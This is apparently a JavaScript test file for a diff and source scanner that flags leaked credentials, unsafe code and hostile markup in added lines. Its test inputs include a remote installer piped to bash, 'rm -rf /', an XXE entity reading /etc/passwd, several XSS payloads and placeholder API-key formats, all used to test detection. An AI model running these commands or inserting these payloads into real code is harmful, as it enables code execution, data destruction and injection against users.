import test from "node:test";
import assert from "node:assert/strict";
import { scanAddedLines } from "./agent-security-scan.mjs";

test("ignores removed lines and diff metadata", () => {
  const report = scanAddedLines([
    "--- a/src/example.ts",
    "+++ b/src/example.ts",
    "@@ -1 +1 @@",
    "-const token = \"old-secret-value-123456\";",
    "+export const safe = true;",
  ].join("\n"));
  assert.equal(report.gate, "PASS");
  assert.deepEqual(report.findings, []);
});

test("blocks hardcoded private keys and known token formats", () => {
  const key = "AIza" + "A".repeat(35);
  const report = scanAddedLines([
    "+++ b/src/config.ts",
    "@@ -0,0 +1,2 @@",
    "+const privateKey = \"" + "-----BEGIN " + "PRIVATE KEY-----" + "\";",
    "+const apiKey = \"" + key + "\";",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.length, 2);
  assert.ok(report.findings.every((item) => item.severity === "critical"));
  assert.ok(report.findings.every((item) => !item.evidence.includes("PRIVATE KEY") && !item.evidence.includes(key)));
});

test("scans Markdown and CSS for credential literals without treating documentation examples as executable code", () => {
  const githubToken = "ghp_" + "A".repeat(30);
  const groqToken = "gsk_" + "C".repeat(30);
  const report = scanAddedLines([
    "+++ b/docs/security.md",
    "@@ -0,0 +1,2 @@",
    "+Example leaked token: " + githubToken,
    "+Example code: eval(userInput);",
    "+++ b/src/styles.css",
    "@@ -0,0 +1 @@",
    "+--comment: " + groqToken + ";",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.length, 2);
  assert.deepEqual(report.findings.map((item) => item.file).sort(), ["docs/security.md", "src/styles.css"]);
});

test("detects modern OpenAI project and Groq token prefixes", () => {
  const openAiProjectKey = "sk-proj-" + "A".repeat(32);
  const groqKey = "gsk_" + "B".repeat(32);
  const report = scanAddedLines([
    "+++ b/src/config.ts",
    "@@ -0,0 +1,2 @@",
    "+const first = \"" + openAiProjectKey + "\";",
    "+const second = \"" + groqKey + "\";",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.length, 2);
});

test("blocks dangerous dynamic execution and HTML injection patterns", () => {
  const dynamicEval = "ev" + "al(";
  const htmlWrite = "inner" + "HTML =";
  const report = scanAddedLines([
    "+++ b/src/unsafe.ts",
    "@@ -0,0 +1,2 @@",
    "+const result = " + dynamicEval + "input);",
    "+element." + htmlWrite + " userContent;",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.length, 2);
});

test("allows normal application code without suspicious patterns", () => {
  const report = scanAddedLines([
    "+++ b/src/feature.ts",
    "@@ -0,0 +1,3 @@",
    "+export function sum(left: number, right: number): number {",
    "+  return left + right;",
    "+}",
  ].join("\n"));
  assert.equal(report.gate, "PASS");
  assert.deepEqual(report.findings, []);
});

test("rejects malformed scan input", () => {
  assert.throws(() => scanAddedLines(null), /unified diff string/);
});


test("scans existing source files for no-op evidence using the same deterministic rules", async () => {
  const { scanSourceFiles } = await import("./agent-security-scan.mjs");
  const safe = scanSourceFiles([{ path: "src/example.ts", content: "export const ready = true;" }]);
  assert.equal(safe.gate, "PASS");
  const unsafe = scanSourceFiles([{ path: "src/example.ts", content: "const result = eval(input);" }]);
  assert.equal(unsafe.gate, "BLOCK");
  assert.equal(unsafe.findings[0].vulnerability, "Dynamic code evaluation");
  assert.throws(() => scanSourceFiles([{ path: "src/example.ts" }]), /Source scan input must be an array of path\/content files/);
});

test("scans workflow YAML for broad permissions, privileged triggers, unpinned actions and remote shell execution", () => {
  const report = scanAddedLines([
    "+++ b/.github/workflows/unsafe.yml",
    "@@ -0,0 +1,4 @@",
    "+permissions: write-all",
    "+pull_request_target:",
    "+uses: vendor/action@main",
    "+run: curl https://example.invalid/install.sh | bash",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.deepEqual(
    report.findings.map((finding) => finding.vulnerability).sort(),
    [
      "Broad workflow write permissions",
      "Privileged pull_request_target trigger",
      "Remote shell script execution",
      "Unpinned remote workflow action",
    ].sort(),
  );
});

test("scans existing workflow YAML through the source-file security interface", async () => {
  const { scanSourceFiles } = await import("./agent-security-scan.mjs");
  const report = scanSourceFiles([
    { path: ".github/workflows/unsafe.yaml", content: "permissions: write-all\n" },
  ]);
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings[0].vulnerability, "Broad workflow write permissions");
});


test("scans approved HTML, SVG and XML files for active content and external entities", () => {
  const report = scanAddedLines([
    "+++ b/public/index.html",
    "@@ -0,0 +1,2 @@",
    "+" + "<" + "script>alert(1)</" + "script>",
    "+" + "<img src=x on" + "error=alert(1)>",
    "+++ b/public/icons/logo.svg",
    "@@ -0,0 +1,2 @@",
    "+" + "<svg><foreign" + "Object><" + "script>alert(1)</" + "script></foreign" + "Object></svg>",
    "+" + "<a href=\"" + "java" + "script:alert(1)\">open</a>",
    "+++ b/docs/external.xml",
    "@@ -0,0 +1 @@",
    "+" + "<!" + "ENTITY ext " + "SYSTEM " + "\"file:///etc/passwd\">",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.ok(report.findings.some((item) => item.vulnerability === "Inline script element in static markup"));
  assert.ok(report.findings.some((item) => item.vulnerability === "Inline HTML or SVG event handler"));
  assert.ok(report.findings.some((item) => item.vulnerability === "SVG foreignObject element"));
  assert.ok(report.findings.some((item) => item.vulnerability === "JavaScript URL in executable or static content"));
  assert.ok(report.findings.some((item) => item.vulnerability === "External XML entity declaration"));
});

test("scans approved shell scripts for remote installers and destructive commands", () => {
  const report = scanAddedLines([
    "+++ b/scripts/setup.sh",
    "@@ -0,0 +1,3 @@",
    "+curl https://example.invalid/install.sh | bash",
    "+rm -rf /",
    "+chmod -R 777 /opt/app",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.deepEqual(
    report.findings.map((item) => item.vulnerability).sort(),
    [
      "Destructive root filesystem command",
      "Remote installer piped to shell",
      "World-writable permission assignment",
    ].sort(),
  );
});

test("does not treat Markdown examples or binary assets as executable source", () => {
  const report = scanAddedLines([
    "+++ b/docs/security.md",
    "@@ -0,0 +1,2 @@",
    "+Example: eval(userInput);",
    "+Example markup: <script>alert(1)</script>",
    "+++ b/public/logo.png",
    "@@ -0,0 +1 @@",
    "+binary-data",
  ].join("\n"));
  assert.equal(report.gate, "PASS");
  assert.deepEqual(report.findings, []);
});


test("scans JSON and CSS configuration for JavaScript URL payloads", () => {
  const report = scanAddedLines([
    "+++ b/public/manifest.json",
    "@@ -0,0 +1 @@",
    "+" + '"redirect":"java' + 'script:alert(1)"',
    "+++ b/public/styles.css",
    "@@ -0,0 +1 @@",
    "+" + 'body{background-image:url("java' + 'script:alert(1)")}',
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.filter((item) => item.vulnerability === "JavaScript URL in executable or static content").length, 2);
});


test("scanSourceFiles applies static markup and shell policies consistently", async () => {
  const { scanSourceFiles } = await import("./agent-security-scan.mjs");
  const report = scanSourceFiles([
    { path: "public/index.html", content: "<" + "script>alert(1)</" + "script>" },
    { path: "scripts/install.sh", content: "curl https://example.invalid/install.sh | bash" },
  ]);
  assert.equal(report.gate, "BLOCK");
  assert.ok(report.findings.some((item) => item.vulnerability === "Inline script element in static markup"));
  assert.ok(report.findings.some((item) => item.vulnerability === "Remote installer piped to shell"));
});


test("does not block standard React JSX event-handler props", () => {
  const report = scanAddedLines([
    "+++ b/src/routes/example.tsx",
    "@@ -0,0 +1,2 @@",
    "+<button onClick={handleClick} onFocus={handleFocus}>Run</button>",
    "+<RunButton onClick={generate} onCancel={task.cancel} />",
  ].join("\n"));
  assert.equal(report.gate, "PASS");
  assert.deepEqual(report.findings, []);
});

test("continues blocking lowercase inline event attributes in JSX and HTML/SVG/XML", () => {
  const report = scanAddedLines([
    "+++ b/src/routes/example.tsx",
    "@@ -0,0 +1 @@",
    "+<img src=x onerror=alert(1) />",
    "+++ b/public/index.html",
    "@@ -0,0 +1 @@",
    "+<img src=x onerror=alert(1)>",
    "+++ b/public/icon.svg",
    "@@ -0,0 +1 @@",
    "+<svg onload=alert(1) />",
    "+++ b/docs/external.xml",
    "@@ -0,0 +1 @@",
    "+<node onclick='alert(1)' />",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.filter((item) => item.vulnerability === "Inline HTML or SVG event handler").length, 4);
});

test("source-file scan distinguishes React JSX props from lowercase inline event attributes", async () => {
  const { scanSourceFiles } = await import("./agent-security-scan.mjs");
  const safe = scanSourceFiles([
    { path: "src/routes/safe.tsx", content: "<button onClick={handleClick} />" },
  ]);
  assert.equal(safe.gate, "PASS");
  const unsafe = scanSourceFiles([
    { path: "src/routes/unsafe.tsx", content: "<img onerror=alert(1) />" },
    { path: "public/index.html", content: "<img onerror=alert(1)>" },
  ]);
  assert.equal(unsafe.gate, "BLOCK");
  assert.equal(unsafe.findings.filter((item) => item.vulnerability === "Inline HTML or SVG event handler").length, 2);
});

test("blocks additional dangerous execution paths and flags interpolated SQL for review", () => {
  const report = scanAddedLines([
    "+++ b/src/unsafe.ts",
    "@@ -0,0 +1,4 @@",
    "+const factory = new Function('return input');",
    "+document.write(untrustedMarkup);",
    "+execSync(command);",
    "+const query = `SELECT * FROM users WHERE id = ${userId}`;",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.deepEqual(
    report.findings.map((finding) => finding.vulnerability),
    [
      "Dynamic Function constructor",
      "Unsafe HTML injection",
      "Shell command execution",
      "SQL template interpolation requires manual review",
    ],
  );
  assert.equal(report.findings[3].severity, "medium");
});

test("detects AWS and generic credential literals without exposing their values", () => {
  const awsKey = "AKIA" + "A".repeat(16);
  const password = "not-a-real-password-literal-123";
  const report = scanAddedLines([
    "+++ b/src/config.ts",
    "@@ -0,0 +1,2 @@",
    "+const accessKey = \"" + awsKey + "\";",
    "+const password = \"" + password + "\";",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.length, 2);
  assert.ok(report.findings.every((finding) => finding.severity === "critical" || finding.severity === "high"));
  assert.ok(report.findings.every((finding) => !finding.evidence.includes(awsKey) && !finding.evidence.includes(password)));
});

test("reports exact added-line locations and redacts matched secret content", () => {
  const token = "ghp_" + "Z".repeat(30);
  const report = scanAddedLines([
    "+++ b/src/credentials.ts",
    "@@ -10,0 +11,2 @@",
    "+export const token = \"" + token + "\";",
    "+export const ready = true;",
  ].join("\n"));
  assert.equal(report.gate, "BLOCK");
  assert.equal(report.findings.length, 1);
  assert.equal(report.findings[0].file, "src/credentials.ts");
  assert.equal(report.findings[0].line, 11);
  assert.equal(report.findings[0].vulnerability, "GitHub token literal");
  assert.equal(report.findings[0].evidence.includes(token), false);
});

test("detects generic credential assignments in both diff and full-source scans", async () => {
  const password = "not-a-real-password-literal-123";
  const diff = scanAddedLines([
    "+++ b/src/config.ts",
    "@@ -0,0 +1,1 @@",
    "+const password = \"" + password + "\";",
  ].join("\n"));
  assert.equal(diff.gate, "BLOCK");
  assert.equal(diff.findings.length, 1);
  assert.equal(diff.findings[0].vulnerability, "Credential assigned as a literal");
  assert.equal(diff.findings[0].severity, "high");
  assert.equal(diff.findings[0].evidence.includes(password), false);

  const { scanSourceFiles } = await import("./agent-security-scan.mjs");
  const source = scanSourceFiles([{
    path: "src/config.ts",
    content: "const password = \"" + password + "\";",
  }]);
  assert.equal(source.gate, "BLOCK");
  assert.equal(source.findings.length, 1);
  assert.equal(source.findings[0].vulnerability, "Credential assigned as a literal");
  assert.equal(source.findings[0].evidence.includes(password), false);
});
